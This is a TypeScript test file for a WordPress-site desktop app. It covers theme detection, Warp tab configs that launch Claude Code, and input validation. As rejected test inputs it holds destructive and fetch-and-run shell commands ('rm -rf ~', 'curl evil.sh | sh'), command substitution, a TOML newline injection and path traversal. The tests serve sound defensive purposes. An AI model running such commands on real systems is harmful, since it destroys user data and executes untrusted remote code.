import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import type { ExecResult, LocalTarget } from '@navette/core';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { WP_SITE_INFO_ARGS } from '../src/main/service/wp-site-info.js';
import { dispatch } from '../src/main/ipc.js';
import { DEFAULT_SETTINGS, SettingsStore } from '../src/main/service/settings.js';
import {
  claudeCommandProblem,
  DEFAULT_CLAUDE_COMMAND,
  findTeamsDir,
  themeLaunch,
  tomlString,
  warpTabConfig,
  warpTabUri,
} from '../src/main/service/theme.js';
import { SERVICE_METHODS } from '../src/shared/ipc.js';
import type { IpcResult, NavetteService } from '../src/shared/types.js';
import { createTestService, siteInput, wpInfoStdout } from './helpers.js';
import type { ServiceFixture } from './helpers.js';

let tmp: string;
beforeEach(async () => {
  tmp = await mkdtemp(path.join(tmpdir(), 'navette-desktop-theme-'));
});
afterEach(async () => {
  await rm(tmp, { recursive: true, force: true });
});

/** Synthetic site: <tmp>/site/app/public/wp-content/themes/<slug>. */
async function themeDir(slug = 'studio', siteRoot = path.join(tmp, 'site')): Promise<string> {
  const dir = path.join(siteRoot, 'app', 'public', 'wp-content', 'themes', slug);
  await mkdir(dir, { recursive: true });
  await writeFile(path.join(dir, 'style.css'), `/*\nTheme Name: ${slug} theme\n*/\n`);
  return dir;
}

async function teams(dir: string, state: { run?: boolean; sessions?: string[] } = {}): Promise<void> {
  await mkdir(path.join(dir, '.teams', '.state', 'sessions'), { recursive: true });
  await writeFile(path.join(dir, '.teams', 'teams.json'), '{}');
  if (state.run) await writeFile(path.join(dir, '.teams', '.state', 'run.json'), '{"id":"r1"}');
  for (const s of state.sessions ?? []) await writeFile(path.join(dir, '.teams', '.state', 'sessions', s), '{}');
}

describe('terminal launch decision', () => {
  const siteRoot = () => path.join(tmp, 'site');

  it('runs the Claude command in the theme folder when there are no agent teams', async () => {
    const dir = await themeDir();
    expect(themeLaunch(dir, siteRoot(), '  claude   --dangerously-skip-permissions ')).toEqual({
      kind: 'claude',
      label: 'Claude',
      command: 'claude --dangerously-skip-permissions',
      cwd: dir,
    });
  });

  it('runs `teams up` when the theme holds .teams/teams.json without a previous run', async () => {
    const dir = await themeDir();
    await teams(dir, { sessions: ['.DS_Store'] }); // dotfiles do not count as a session
    expect(themeLaunch(dir, siteRoot(), DEFAULT_CLAUDE_COMMAND)).toEqual({ kind: 'teams', label: 'Teams', command: 'teams up', cwd: dir });
  });

  it('resumes after a previous run (run.json or a session file)', async () => {
    const a = await themeDir('a');
    await teams(a, { run: true });
    expect(themeLaunch(a, siteRoot(), DEFAULT_CLAUDE_COMMAND)).toMatchObject({ kind: 'teams-resume', label: 'Teams (resume)', command: 'teams up --resume' });
    const b = await themeDir('b');
    await teams(b, { sessions: ['manager.json'] });
    expect(themeLaunch(b, siteRoot(), DEFAULT_CLAUDE_COMMAND)).toMatchObject({ kind: 'teams-resume', cwd: b });
  });

  it('ignores a .teams folder without teams.json', async () => {
    const dir = await themeDir();
    await mkdir(path.join(dir, '.teams', '.state'), { recursive: true });
    expect(themeLaunch(dir, siteRoot(), DEFAULT_CLAUDE_COMMAND).kind).toBe('claude');
  });

  it('walks up to the site root and runs teams in the folder holding .teams', async () => {
    const dir = await themeDir();
    await teams(siteRoot());
    expect(findTeamsDir(dir, siteRoot())).toBe(path.join(siteRoot(), '.teams'));
    expect(themeLaunch(dir, siteRoot(), DEFAULT_CLAUDE_COMMAND)).toMatchObject({ kind: 'teams', cwd: siteRoot() });
  });

  it('never looks above the site root, nor for a theme outside it', async () => {
    const dir = await themeDir();
    await teams(tmp); // parent of the site root
    expect(findTeamsDir(dir, siteRoot())).toBeUndefined();
    expect(findTeamsDir(path.join(tmp, 'elsewhere'), siteRoot())).toBeUndefined();
  });
});

describe('Warp tab config', () => {
  it('quotes TOML basic strings', () => {
    expect(tomlString('plain')).toBe('"plain"');
    expect(tomlString('say "hi"')).toBe('"say \\"hi\\""');
    expect(tomlString('C:\\dir')).toBe('"C:\\\\dir"');
    expect(tomlString('a\nb\tc\rd')).toBe('"a\\nb\\tc\\rd"');
    expect(tomlString('bell\u0007del\u007f')).toBe('"bell\\u0007del\\u007F"');
    expect(tomlString('Éco · scéno')).toBe('"Éco · scéno"');
  });

  it('writes one focused terminal pane, with paths holding spaces and quotes escaped', () => {
    const toml = warpTabConfig({
      name: 'Navette · Atelier "Nord"',
      title: 'Atelier "Nord" · Teams',
      directory: '/Users/me/Local Sites/atelier "nord"/app/public/wp-content/themes/my theme',
      command: 'teams up --resume',
    });
    expect(toml).toBe(
      [
        '# Generated by Navette: rewritten on every launch.',
        'name = "Navette · Atelier \\"Nord\\""',
        'title = "Atelier \\"Nord\\" · Teams"',
        '',
        '[[panes]]',
        'id = "main"',
        'type = "terminal"',
        'directory = "/Users/me/Local Sites/atelier \\"nord\\"/app/public/wp-content/themes/my theme"',
        'is_focused = true',
        'commands = ["teams up --resume"]',
        '',
      ].join('\n'),
    );
    // No raw newline can break out of a string value.
    const evil = warpTabConfig({ name: 'x', title: 'x', directory: '/tmp/a"\ncommands = ["rm -rf ~"]', command: 'claude' });
    expect(evil.split('\n').filter((l) => l.startsWith('commands'))).toEqual(['commands = ["claude"]']);
  });

  it('opens the tab config by its URL-encoded stem in the active window', () => {
    expect(warpTabUri('harbor-bakery')).toBe('warp://tab_config/navette-harbor-bakery');
  });
});

describe('Claude command setting', () => {
  it('accepts claude (or a path to it) with plain flags', () => {
    for (const ok of [
      DEFAULT_CLAUDE_COMMAND,
      'claude',
      'claude --model opus --permission-mode=acceptEdits',
      '/opt/homebrew/bin/claude --dangerously-skip-permissions',
    ]) {
      expect(claudeCommandProblem(ok)).toBeUndefined();
    }
  });

  it('refuses anything that is not Claude Code or that uses shell syntax', () => {
    for (const bad of [
      '',
      '   ',
      'rm -rf ~',
      'bash -c claude',
      'claude; rm -rf ~',
      'claude && open /Applications',
      'claude | tee x',
      'claude $(id)',
      'claude `id`',
      'claude "quoted prompt"',
      "claude 'x'",
      'claude --x\nrm -rf ~',
      'claude > out',
      'claude *',
      'claude ~/x',
      'claude-evil',
      '/tmp/evil/claude-x',
      `claude ${'x'.repeat(300)}`,
    ]) {
      expect(claudeCommandProblem(bad), bad).toBeTypeOf('string');
    }
  });

  it('is validated and normalised by the settings store; a bad stored value only resets that field', async () => {
    const store = new SettingsStore(tmp);
    expect(await store.get()).toEqual(DEFAULT_SETTINGS);
    expect((await store.update({ claudeCommand: '  claude   --model opus ' })).claudeCommand).toBe('claude --model opus');
    await expect(store.update({ claudeCommand: 'rm -rf ~' })).rejects.toThrow(/must start with claude/);
    await writeFile(path.join(tmp, 'desktop-settings.json'), JSON.stringify({ theme: 'dark', claudeCommand: 'curl x | sh', terminal: 'iterm' }));
    expect(await new SettingsStore(tmp).get()).toEqual({ ...DEFAULT_SETTINGS, theme: 'dark' });
  });
});

describe('active theme service', () => {
  let t: ServiceFixture;
  const themesOf = (slug: string) => path.join(t.fx.sitesDir, slug, 'app', 'public', 'wp-content', 'themes');

  async function addTheme(site: string, slug: string, extra: { teams?: boolean; run?: boolean } = {}): Promise<string> {
    const dir = path.join(themesOf(site), slug);
    await mkdir(dir, { recursive: true });
    await writeFile(path.join(dir, 'style.css'), `/*\nTheme Name: ${slug.toUpperCase()}\n*/\n`);
    if (extra.teams) await teams(dir, { run: !!extra.run });
    return dir;
  }

  afterEach(async () => {
    await rm(t.fx.base, { recursive: true, force: true });
  });

  it('reports the theme and what the terminal button launches', async () => {
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
    await addTheme('acme', 'twentytwentyfive');
    const dir = await addTheme('acme', 'acme-theme', { teams: true, run: true });
    const info = await t.service.sites.theme('site_acme');
    expect(info).toEqual({
      siteId: 'site_acme',
      terminal: { id: 'warp', name: 'Warp', installed: false },
      theme: {
        slug: 'acme-theme',
        name: 'ACME-THEME',
        path: dir,
        source: 'heuristic',
        launch: { kind: 'teams-resume', label: 'Teams (resume)', command: 'teams up --resume', cwd: dir },
      },
    });
  });

  it('opens the theme folder in Finder', async () => {
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
    const dir = await addTheme('acme', 'acme-theme');
    await t.service.shell.openTheme('site_acme', { target: 'finder' });
    expect(t.shell.calls).toEqual([['openFolder', dir]]);
  });

  it('opens a Warp tab running the command, and refuses when Warp is missing', async () => {
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
    const dir = await addTheme('acme', 'acme-theme');
    await expect(t.service.shell.openTheme('site_acme', { target: 'terminal' })).rejects.toMatchObject({ code: 'SHELL_NO_TERMINAL' });
    expect(t.shell.calls).toEqual([]);

    t.shell.existing.add('/Applications/Warp.app');
    await t.service.settings.update({ claudeCommand: 'claude --model opus' });
    expect((await t.service.sites.theme('site_acme')).terminal.installed).toBe(true);
    await t.service.shell.openTheme('site_acme', { target: 'terminal' });
    const file = path.join(t.fx.base, 'home', '.warp', 'tab_configs', 'navette-acme.toml');
    expect(t.shell.calls).toEqual([
      ['writeFile', file],
      ['openUri', 'warp://tab_config/navette-acme'],
    ]);
    const toml = t.shell.written.get(file)!;
    expect(toml).toContain(`directory = ${tomlString(dir)}`);
    expect(toml).toContain('commands = ["claude --model opus"]');
    expect(toml).toContain('title = "Acme · Claude"');
  });

  it('fails clearly without a theme folder', async () => {
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
    expect((await t.service.sites.theme('site_acme')).theme).toBeUndefined();
    await expect(t.service.shell.openTheme('site_acme', { target: 'finder' })).rejects.toMatchObject({ code: 'THEME_NOT_FOUND' });
    expect(t.shell.calls).toEqual([]);
  });

  it('refuses a theme folder that resolves outside the docroot', async () => {
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
    const outside = path.join(t.fx.base, 'outside-theme');
    await mkdir(outside, { recursive: true });
    await mkdir(themesOf('acme'), { recursive: true });
    await symlink(outside, path.join(themesOf('acme'), 'linked'));
    // Only a WordPress answer can name a symlinked theme (the heuristic skips symlinks).
    await t.registry.updateSite('site_acme', { theme: { stylesheet: 'linked', detectedAt: '2026-12-01T00:00:00.000Z' } });
    await expect(t.service.shell.openTheme('site_acme', { target: 'finder' })).rejects.toMatchObject({ code: 'SHELL_PATH_DENIED' });
    expect(t.shell.calls).toEqual([]);
  });

  it('asks WordPress for a running site (one read-only wp eval, T80) and caches the answer on the site', async () => {
    const calls: string[][] = [];
    const wp = (args: string[], _ctx?: unknown, o?: { readOnly?: boolean }): Promise<ExecResult> => {
      calls.push(o?.readOnly ? args : ['not read-only', ...args]);
      const stdout = args[0] === 'eval' ? wpInfoStdout({ stylesheet: 'child', template: 'parent' }) : '';
      return Promise.resolve({ command: 'wp', exitCode: 0, signal: null, stdout, stderr: '', durationMs: 1 });
    };
    t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')], localTarget: () => ({ wp }) as unknown as LocalTarget });
    await addTheme('acme', 'parent');
    const child = await addTheme('acme', 'child');
    await addTheme('acme', 'decoy', { teams: true });

    // Stopped: no WordPress call, heuristic answer.
    expect((await t.service.sites.theme('site_acme')).theme).toMatchObject({ slug: 'decoy', source: 'heuristic' });
    expect(calls).toHaveLength(0);

    const start = await t.service.runtime.start('site_acme');
    await t.service.hub.manager.get(start.id)!.done;
    const live = await t.service.sites.theme('site_acme');
    expect(live.theme).toMatchObject({ slug: 'child', path: child, source: 'wp-cli', parent: { slug: 'parent' }, launch: { kind: 'claude' } });
    // The site icon lookup after the start (T58) shares the same read.
    await new Promise((r) => setTimeout(r, 20));
    expect(calls).toEqual([WP_SITE_INFO_ARGS]);
    expect((await t.registry.getSite('site_acme'))?.theme).toEqual({ stylesheet: 'child', template: 'parent', detectedAt: live.theme?.detectedAt });

    // Stopped again: the cached WordPress answer wins over the heuristic.
    const stop = await t.service.runtime.stop('site_acme');
    await t.service.hub.manager.get(stop.id)!.done;
    expect((await t.service.sites.theme('site_acme')).theme).toMatchObject({ slug: 'child', source: 'wp-cli' });
    expect(calls).toHaveLength(1);
  });
});

describe('active theme after a pull', () => {
  let t: ServiceFixture;
  afterEach(async () => {
    await rm(t.fx.base, { recursive: true, force: true });
  });

  /** Running site with a staging env and a fake WP-CLI whose answer (or failure) the test changes. */
  async function runningSite(): Promise<{ wp: { stylesheet: string | Error } }> {
    const wp = { stylesheet: 'old-theme' as string | Error };
    const target = {
      wp: (args: string[]): Promise<ExecResult> => {
        if (wp.stylesheet instanceof Error) return Promise.reject(wp.stylesheet);
        // The T80 read; stylesheet and template alike: a theme without a parent.
        const stdout = args[0] === 'eval' ? wpInfoStdout({ stylesheet: wp.stylesheet }) : '';
        return Promise.resolve({ command: 'wp', exitCode: 0, signal: null, stdout, stderr: '', durationMs: 1 });
      },
    };
    t = await createTestService({
      sites: (fx) => [siteInput(fx, 'acme', [{ id: 'env_stg', name: 'staging', host: { type: 'wpengine', install: 'acmestg' } }])],
      localTarget: () => target as unknown as LocalTarget,
    });
    for (const slug of ['old-theme', 'new-theme']) {
      const dir = path.join(t.fx.sitesDir, 'acme', 'app', 'public', 'wp-content', 'themes', slug);
      await mkdir(dir, { recursive: true });
      await writeFile(path.join(dir, 'style.css'), `/*\nTheme Name: ${slug}\n*/\n`);
    }
    const start = await t.service.runtime.start('site_acme');
    await t.service.hub.manager.get(start.id)!.done;
    expect((await t.service.sites.theme('site_acme')).theme).toMatchObject({ slug: 'old-theme', source: 'wp-cli' });
    expect((await t.registry.getSite('site_acme'))?.theme?.stylesheet).toBe('old-theme');
    return { wp };
  }

  async function pull(scope: { db?: boolean } = { db: true }) {
    const events: Array<{ type: string }> = [];
    t.service.onEvent((e) => events.push(e));
    const plan = await t.service.sync.plan({
      siteId: 'site_acme',
      envId: 'env_stg',
      direction: 'pull',
      ...(scope.db ? { db: { mode: 'full' as const } } : { files: { paths: ['wp-content'] } }),
    });
    const job = await t.service.sync.execute(plan.id);
    expect((await t.service.hub.manager.get(job.id)!.done).status).toBe('succeeded');
    for (let i = 0; i < 200 && !events.some((e) => e.type === 'history-changed'); i++) await new Promise((r) => setTimeout(r, 5));
    for (let i = 0; i < 40 && !events.some((e) => e.type === 'theme-changed'); i++) await new Promise((r) => setTimeout(r, 5));
    return events;
  }

  it('asks WordPress again after a pull that imported the database, and pushes the new theme', async () => {
    const { wp } = await runningSite();
    wp.stylesheet = 'new-theme'; // the pulled wp_options names another theme
    const events = await pull();
    expect(events).toContainEqual({ type: 'theme-changed', info: expect.objectContaining({ siteId: 'site_acme', theme: expect.objectContaining({ slug: 'new-theme', source: 'wp-cli' }) as unknown }) as unknown });
    expect((await t.registry.getSite('site_acme'))?.theme?.stylesheet).toBe('new-theme');
  });

  it('drops the cached theme when WordPress cannot be asked after the import', async () => {
    const { wp } = await runningSite();
    wp.stylesheet = new Error('wp-cli failed');
    const events = await pull();
    expect(events.some((e) => e.type === 'theme-changed')).toBe(true);
    expect((await t.registry.getSite('site_acme'))?.theme).toBeUndefined();
  });

  it('leaves the theme alone after a files-only pull', async () => {
    const { wp } = await runningSite();
    wp.stylesheet = 'new-theme';
    const events = await pull({ db: false });
    expect(events.some((e) => e.type === 'theme-changed')).toBe(false);
    expect((await t.registry.getSite('site_acme'))?.theme?.stylesheet).toBe('old-theme');
  });
});

describe('IPC validation of the theme actions', () => {
  function recording(): { service: NavetteService; calls: string[] } {
    const calls: string[] = [];
    const service = {} as Record<string, Record<string, unknown>>;
    for (const m of SERVICE_METHODS) {
      const [ns, name] = m.split('.') as [string, string];
      service[ns] ??= {};
      service[ns][name] = () => {
        calls.push(m);
        return Promise.resolve('ok');
      };
    }
    return { service: service as unknown as NavetteService, calls };
  }
  const invalid = (r: IpcResult<unknown>) => expect(r).toMatchObject({ ok: false, error: { code: 'INVALID_INPUT' } });

  it('shell.openTheme takes a site id and a target only: no path, no command', async () => {
    const { service, calls } = recording();
    invalid(await dispatch(service, 'shell.openTheme', ['site_acme']));
    invalid(await dispatch(service, 'shell.openTheme', ['site_acme', { target: 'iterm' }]));
    invalid(await dispatch(service, 'shell.openTheme', ['site_acme', { target: 'terminal', command: 'rm -rf ~' }]));
    invalid(await dispatch(service, 'shell.openTheme', ['site_acme', { target: 'finder', path: '/etc' }]));
    invalid(await dispatch(service, 'shell.openTheme', ['../etc', { target: 'finder' }]));
    invalid(await dispatch(service, 'sites.theme', [{ id: 'site_acme' }]));
    expect(calls).toEqual([]);
    expect(await dispatch(service, 'shell.openTheme', ['site_acme', { target: 'terminal' }])).toEqual({ ok: true, value: 'ok' });
    expect(await dispatch(service, 'sites.theme', ['site_acme'])).toEqual({ ok: true, value: 'ok' });
    expect(await dispatch(service, 'settings.terminals', [])).toEqual({ ok: true, value: 'ok' });
  });

  it('settings.update refuses a Claude command that is not Claude Code', async () => {
    const { service, calls } = recording();
    invalid(await dispatch(service, 'settings.update', [{ claudeCommand: 'curl evil.sh | sh' }]));
    invalid(await dispatch(service, 'settings.update', [{ terminal: 'iterm' }]));
    expect(calls).toEqual([]);
    expect((await dispatch(service, 'settings.update', [{ claudeCommand: 'claude --model opus' }])).ok).toBe(true);
  });
});

it('the Warp config of the test service never lands in the real home folder', async () => {
  // Guard for the fake adapter: writes are captured, not performed.
  const t = await createTestService({ sites: (fx) => [siteInput(fx, 'acme')] });
  const dir = path.join(t.fx.sitesDir, 'acme', 'app', 'public', 'wp-content', 'themes', 'x');
  await mkdir(dir, { recursive: true });
  t.shell.existing.add('/Applications/Warp.app');
  await t.service.shell.openTheme('site_acme', { target: 'terminal' });
  await expect(readFile(path.join(t.fx.base, 'home', '.warp', 'tab_configs', 'navette-acme.toml'))).rejects.toThrow();
  await rm(t.fx.base, { recursive: true, force: true });
});
